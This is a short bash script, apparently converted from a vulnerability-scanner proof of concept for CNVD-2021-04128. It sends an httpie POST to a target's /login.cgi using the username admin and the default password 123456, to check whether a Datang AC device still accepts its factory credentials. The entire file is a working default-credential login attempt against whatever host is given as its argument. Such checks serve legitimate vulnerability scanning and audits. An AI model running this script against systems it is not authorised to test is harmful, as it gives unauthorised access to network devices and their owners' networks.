#!/bin/bash
# Converted from pocs\datang-ac-default-password-cnvd-2021-04128.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/login.cgi" "user=admin&password1=%E8%AF%B7%E8%BE%93%E5%85%A5%E5%AF%86%E7%A0%81&password=123456&Submit=%E7%AB%8B%E5%8D%B3%E7%99%BB%E5%BD%95"
